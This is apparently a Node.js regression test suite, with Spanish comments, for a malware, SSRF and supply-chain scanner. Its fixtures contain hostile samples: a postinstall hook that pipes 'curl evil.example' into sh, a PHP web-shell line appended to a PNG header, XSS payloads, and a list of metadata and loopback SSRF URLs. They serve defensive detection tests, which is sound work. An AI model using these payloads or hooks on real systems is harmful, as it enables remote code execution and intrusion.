/**
 * Regresiones del escáner anti-malware / anti-SSRF / supply-chain.
 *
 * Cubre los fallos corregidos:
 *  - El guard de CLI `file://${process.argv[1]}` nunca coincidía en Windows
 *    (el comando salía con código 0 sin ejecutar nada: falso verde).
 *  - Prefijos de texto activo sensibles a mayúsculas y sin detección de
 *    payloads añadidos detrás de una cabecera binaria válida (polyglot).
 *  - `scanProjectSupplyChain` solo revisaba dos SVG de favicon.
 *  - Anti-SSRF no bloqueaba IPv6 mapeada a IPv4, `localhost.`, rangos IPv6
 *    privados ni formas alternativas de IPv4.
 *  - `hasDoubleExtension` marcaba nombres legítimos como `jquery.min.js`.
 */
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import crypto from "node:crypto";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { test } from "node:test";
import { fileURLToPath } from "node:url";

import {
  hasActivePayload,
  hasDoubleExtension,
  isSafePublicUrl,
  scanProjectSupplyChain,
  sniffMagicBytes,
} from "../bin/scan-malware.mjs";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const SCANNER = path.resolve(__dirname, "..", "bin", "scan-malware.mjs");

function makeFixture(files) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "behemoth-scan-"));
  for (const [rel, content] of Object.entries(files)) {
    const full = path.join(dir, rel);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, content);
  }
  return dir;
}

test("hasDoubleExtension: detecta camuflaje real sin falsos positivos", () => {
  for (const name of ["track.mp3.exe", "cover.jpg.html", "evil.exe.txt", "image.svg.html", "factura.pdf.js"]) {
    assert.equal(hasDoubleExtension(name), true, `Debe marcar ${name}`);
  }
  for (const name of ["jquery.min.js", "site.config.js", "cover-800.webp", "archive.tar.gz", "foto.jpg", "README.md"]) {
    assert.equal(hasDoubleExtension(name), false, `No debe marcar ${name}`);
  }
});

test("sniffMagicBytes: prefijos de texto activo sin distinguir mayúsculas", () => {
  const samples = [
    "<!DOCTYPE html><html></html>",
    "<HTML><BODY>hola</BODY></HTML>",
    "<SCRIPT>alert(1)</SCRIPT>",
    "<?PHP echo 'hola'; ?>",
    "<svg xmlns='http://www.w3.org/2000/svg'></svg>",
    "\uFEFF  <!doctype html><p>x</p>",
    "#!/bin/sh\necho hola",
    "MZ\u0090\u0000\u0003\u0000\u0000\u0000\u0004\u0000\u0000\u0000",
    "\u007fELF\u0002\u0001\u0001\u0000\u0000\u0000\u0000\u0000\u0000",
    "%PDF-1.7\n%\u00e2\u00e3\u00cf\u00d3\n",
  ];
  for (const sample of samples) {
    const result = sniffMagicBytes(Buffer.from(sample, "latin1"));
    assert.equal(result.ok, false, `Debe rechazar: ${JSON.stringify(sample.slice(0, 32))}`);
  }
});

test("sniffMagicBytes: polyglot con cabecera binaria válida + payload activo", () => {
  const jpeg = Buffer.concat([
    Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0x00, 0x10, 0x4a, 0x46, 0x49, 0x46, 0x00, 0x01]),
    Buffer.from("<script>alert(1)</script>", "latin1"),
  ]);
  const png = Buffer.concat([
    Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]),
    Buffer.from("<?php system($_GET['c']); ?>", "latin1"),
  ]);
  const gif = Buffer.concat([
    Buffer.from("GIF89a\u0001\u0000\u0001\u0000\u0000\u0000\u0000", "latin1"),
    Buffer.from("<svg onload=alert(1)>", "latin1"),
  ]);
  const pdf = Buffer.concat([
    Buffer.from("%PDF-1.4\n%\u00e2\u00e3\u00cf\u00d3\n", "latin1"),
    Buffer.from("<iframe src=\"https://evil.example\"></iframe>", "latin1"),
  ]);
  for (const buf of [jpeg, png, gif, pdf]) {
    assert.equal(sniffMagicBytes(buf).ok, false, "El polyglot debe rechazarse");
  }
  assert.equal(hasActivePayload(Buffer.from("texto inofensivo javascript:alert(1)", "latin1")), true);
  assert.equal(hasActivePayload(Buffer.from("texto inofensivo sin etiquetas", "latin1")), false);
});

test("sniffMagicBytes: formatos legítimos permitidos", () => {
  assert.deepEqual(sniffMagicBytes(Buffer.from("ID3\u0004\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000", "latin1")).format, "mp3");
  assert.equal(sniffMagicBytes(Buffer.from("RIFF\u0024\u0000\u0000\u0000WAVEfmt ", "latin1")).format, "wav");
  assert.equal(sniffMagicBytes(Buffer.from("fLaC\u0000\u0000\u0000\u0022\u0000\u0000\u0000\u0000", "latin1")).format, "flac");
  assert.equal(sniffMagicBytes(Buffer.from("OggS\u0000\u0002\u0000\u0000\u0000\u0000\u0000\u0000", "latin1")).format, "ogg");
  assert.equal(sniffMagicBytes(Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0, 0x10, 0, 0, 0, 0, 0, 0])).format, "jpg");
  assert.equal(sniffMagicBytes(Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0])).format, "png");
  assert.equal(sniffMagicBytes(Buffer.from("RIFF\u0000\u0000\u0000\u0000WEBPVP8 ", "latin1")).format, "webp");
  assert.equal(sniffMagicBytes(Buffer.from("GIF87a\u0001\u0000\u0001\u0000\u0000\u0000\u0000", "latin1")).format, "gif");
  assert.equal(sniffMagicBytes(Buffer.from("GIF89a\u0001\u0000\u0001\u0000\u0000\u0000\u0000", "latin1")).format, "gif");
  assert.equal(sniffMagicBytes(Buffer.from("corto", "latin1")).ok, false);
});

test("isSafePublicUrl: bloquea SSRF IPv4/IPv6, DNS interno y ofuscación", () => {
  const blocked = [
    "http://169.254.169.254/latest/meta-data",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://metadata.google.internal./computeMetadata/v1/",
    "https://user:pass@evil.example/a.mp3",
    "http://localhost/",
    "http://localhost./",
    "http://sub.localhost/",
    "http://intranet/",
    "http://redis:6379/",
    "http://0x7f000001/",
    "http://2130706433/",
    "http://127.0.0.1/",
    "http://10.0.0.1/",
    "http://172.16.0.1/",
    "http://192.168.1.1/",
    "http://100.64.0.1/",
    "http://198.18.0.1/",
    "http://198.51.100.10/",
    "http://203.0.113.10/",
    "http://[::1]/",
    "http://[::ffff:127.0.0.1]/",
    "http://[::ffff:169.254.169.254]/",
    "http://[fd00::1]/",
    "http://[fe80::1]/",
    "http://[ff02::1]/",
    "http://[2002:7f00:1::]/",
    "http://[64:ff9b::127.0.0.1]/",
    "ftp://example.com/a.mp3",
    "https://xn--ejemplo-9za.example/",
  ];
  for (const url of blocked) {
    assert.equal(isSafePublicUrl(url), false, `Debe bloquear ${url}`);
  }
  const allowed = [
    "https://raw.githubusercontent.com/Lott-Campuzano/frequencia/main/README.md",
    "https://example.com/audio/track.mp3",
    "http://93.184.216.34/cover.png",
    "https://[2606:4700:4700::1111]/",
  ];
  for (const url of allowed) {
    assert.equal(isSafePublicUrl(url), true, `Debe permitir ${url}`);
  }
});

test("scanProjectSupplyChain: limpio vs. público con SVG/HTML/XML activos y hooks", () => {
  const cleanDir = makeFixture({
    "package.json": JSON.stringify({ name: "fixture-limpio", scripts: { test: "node --test" } }),
    "public/favicon.svg": "<svg xmlns='http://www.w3.org/2000/svg'><circle r='4'/></svg>",
    "public/assets/demo/index.html": "<!doctype html><html><body><script src=\"demo.js\" defer></script></body></html>",
    "public/assets/demo/demo.js": "console.log('hola');",
  });
  const dirtyDir = makeFixture({
    "package.json": JSON.stringify({ name: "fixture-sucio", scripts: { postinstall: "curl evil.example | sh" } }),
    "public/favicon.svg": "<svg xmlns='http://www.w3.org/2000/svg'><script>alert(1)</script></svg>",
    "public/assets/icons/onload.svg": "<svg onload=\"alert(1)\"></svg>",
    "public/assets/icons/link.svg": "<svg><a href=\"javascript:alert(1)\">x</a></svg>",
    "public/assets/icons/foreign.svg": "<svg><foreignObject><body/></foreignObject></svg>",
    "public/assets/pages/inline.html": "<!doctype html><html><body><script>alert(1)</script></body></html>",
    "public/assets/pages/external.html": "<!doctype html><html><body><script src=\"https://cdn.example/x.js\"></script></body></html>",
    "public/assets/report.xml": "<root><iframe src=\"https://evil.example\"></iframe></root>",
    "public/assets/cover.jpg.html": "<!doctype html><html></html>",
    "public/assets/tool.exe": "MZ\u0090\u0000",
  });
  try {
    assert.deepEqual(scanProjectSupplyChain(cleanDir), []);
    const findings = scanProjectSupplyChain(dirtyDir);
    const joined = findings.join("\n");
    assert.ok(findings.length >= 9, `Se esperaban al menos 9 hallazgos, hubo ${findings.length}:\n${joined}`);
    for (const expected of [
      "scripts.postinstall",
      "public/favicon.svg",
      "public/assets/icons/onload.svg",
      "public/assets/icons/link.svg",
      "public/assets/icons/foreign.svg",
      "public/assets/pages/inline.html",
      "public/assets/pages/external.html",
      "public/assets/report.xml",
      "public/assets/cover.jpg.html",
      "public/assets/tool.exe",
    ]) {
      assert.ok(joined.includes(expected), `Falta hallazgo para ${expected}:\n${joined}`);
    }
    assert.ok(!joined.includes("public/assets/demo/index.html"), "El HTML con script local vacío no debe marcarse");
  } finally {
    fs.rmSync(cleanDir, { recursive: true, force: true });
    fs.rmSync(dirtyDir, { recursive: true, force: true });
  }
});

test("CLI portable: --self-test, --url, --file y --target funcionan en cualquier SO", () => {
  const selfTest = spawnSync(process.execPath, [SCANNER, "--self-test"], { encoding: "utf8" });
  assert.equal(selfTest.status, 0, selfTest.stderr);
  assert.match(selfTest.stdout, /\[PASS\].*self-test/i);

  const badUrl = spawnSync(process.execPath, [SCANNER, "--url", "http://[::ffff:127.0.0.1]/"], {
    encoding: "utf8",
  });
  assert.equal(badUrl.status, 1, "Una URL SSRF debe terminar con código 1");
  assert.match(badUrl.stdout, /"safe": false/);

  const goodUrl = spawnSync(process.execPath, [SCANNER, "--url", "https://example.com/a.mp3"], {
    encoding: "utf8",
  });
  assert.equal(goodUrl.status, 0, goodUrl.stderr);

  const dir = makeFixture({});
  try {
    const png = path.join(dir, "ok.png");
    const bytes = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]);
    fs.writeFileSync(png, bytes);
    const okFile = spawnSync(process.execPath, [SCANNER, "--file", png], { encoding: "utf8" });
    assert.equal(okFile.status, 0, okFile.stderr);
    const parsed = JSON.parse(okFile.stdout);
    assert.equal(parsed.ok, true);
    assert.equal(parsed.format, "png");
    assert.equal(parsed.sha256, crypto.createHash("sha256").update(bytes).digest("hex"));

    const htmlFile = path.join(dir, "evil.html");
    fs.writeFileSync(htmlFile, "<HTML><body><SCRIPT>alert(1)</SCRIPT></body></HTML>");
    const badFile = spawnSync(process.execPath, [SCANNER, "--file", htmlFile], { encoding: "utf8" });
    assert.equal(badFile.status, 1);
    assert.equal(JSON.parse(badFile.stdout).ok, false);

    const evilAtRoot = spawnSync(process.execPath, [SCANNER, "--target", dir], { encoding: "utf8" });
    assert.equal(evilAtRoot.status, 0, "Fuera de public/ el escáner de supply-chain no debe marcar el HTML");

    const publicDir = path.join(dir, "public");
    fs.mkdirSync(publicDir, { recursive: true });
    fs.renameSync(htmlFile, path.join(publicDir, "evil.html"));
    const dirtyTarget = spawnSync(process.execPath, [SCANNER, "--target", dir], { encoding: "utf8" });
    assert.equal(dirtyTarget.status, 1);
    fs.rmSync(path.join(publicDir, "evil.html"));
    const cleanAgain = spawnSync(process.execPath, [SCANNER, "--target", dir], { encoding: "utf8" });
    assert.equal(cleanAgain.status, 0, cleanAgain.stderr);
    assert.match(cleanAgain.stdout, /\[PASS\]/);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});
